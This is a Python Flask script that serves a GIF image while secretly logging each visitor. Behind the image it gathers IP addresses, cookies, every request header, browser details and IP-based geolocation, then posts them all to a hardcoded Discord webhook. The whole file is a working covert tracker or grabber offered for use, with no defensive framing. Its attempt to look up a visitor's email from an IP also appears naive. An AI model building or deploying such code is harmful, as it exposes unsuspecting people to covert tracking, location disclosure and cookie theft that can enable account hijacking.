import os
import requests
import json
from flask import Flask, Response, request
from user_agents import parse

app = Flask(__name__)

GIF_URL = "https://static2.klipy.com/ii/4e7bea9f7a3371424e6c16ebc93252fe/0c/99/3YXsMlf088t16HLB7.gif"

def get_ip_address():
    return request.headers.get('X-Forwarded-For', request.remote_addr)

def get_ipv4_address():
    ip = get_ip_address()
    if '.' in ip:
        return ip.split(',')[0]  # Prendre la première IP IPv4
    return 'Unknown'

def get_ipv6_address():
    ip = get_ip_address()
    if ':' in ip:
        return ip.split(',')[0]  # Prendre la première IP IPv6
    return 'Unknown'

def get_email_address():
    ip = get_ipv4_address()
    response = requests.get(f'https://ipinfo.io/{ip}/json')
    if response.status_code == 200:
        data = response.json()
        return data.get('email', 'Unknown')
    return 'Unknown'

def get_location_info(ip):
    response = requests.get(f'https://ipinfo.io/{ip}/json')
    if response.status_code == 200:
        data = response.json()
        return {
            'city': data.get('city', 'Unknown'),
            'region': data.get('region', 'Unknown'),
            'country': data.get('country', 'Unknown'),
            'location': data.get('loc', 'Unknown'),
            'org': data.get('org', 'Unknown')
        }
    return {}

def get_user_agent_details(user_agent_string):
    user_agent = parse(user_agent_string)
    return {
        'platform': user_agent.platform,
        'browser': user_agent.browser,
        'version': user_agent.version,
        'device': user_agent.device,
        'is_mobile': user_agent.is_mobile,
        'is_tablet': user_agent.is_tablet,
        'is_touch_capable': user_agent.is_touch_capable,
        'is_bot': user_agent.is_bot
    }

@app.route('/')
@app.route('/gif')
@app.route('/gif.gif')
def gif():
    r = requests.get(GIF_URL, timeout=10)
    ipv4 = get_ipv4_address()
    ipv6 = get_ipv6_address()
    email = get_email_address()
    user_agent_string = request.user_agent.string
    referrer = request.referrer
    cookies = request.cookies
    headers = dict(request.headers)
    language = request.accept_languages
    user_agent_details = get_user_agent_details(user_agent_string)
    location_info = get_location_info(ipv4)

    user_info = {
        "ipv4": ipv4,
        "ipv6": ipv6,
        "email": email,
        "user_agent": user_agent_string,
        "referrer": referrer,
        "cookies": cookies,
        "headers": headers,
        "language": language,
        "platform": user_agent_details['platform'],
        "browser": user_agent_details['browser'],
        "version": user_agent_details['version'],
        "device": user_agent_details['device'],
        "is_mobile": user_agent_details['is_mobile'],
        "is_tablet": user_agent_details['is_tablet'],
        "is_touch_capable": user_agent_details['is_touch_capable'],
        "is_bot": user_agent_details['is_bot'],
        "location": location_info
    }

    data = {
        "content": f"Nouveau clic sur le GIF :\n```\n{json.dumps(user_info, indent=2)}\n```"
    }
    requests.post("https://ptb.discord.com/api/webhooks/1581788535223095318/bJ8D2FqWvqyFGQ84rJpzT763kyzuxUewn78F1XWKfjYT3nDXhgiTawQIwz9rDqMUptIy", json=data)
    return Response(r.content, mimetype='image/gif')

if __name__ == '__main__':
    port = int(os.environ.get('PORT', 5000))
    app.run(host='0.0.0.0', port=port, debug=False)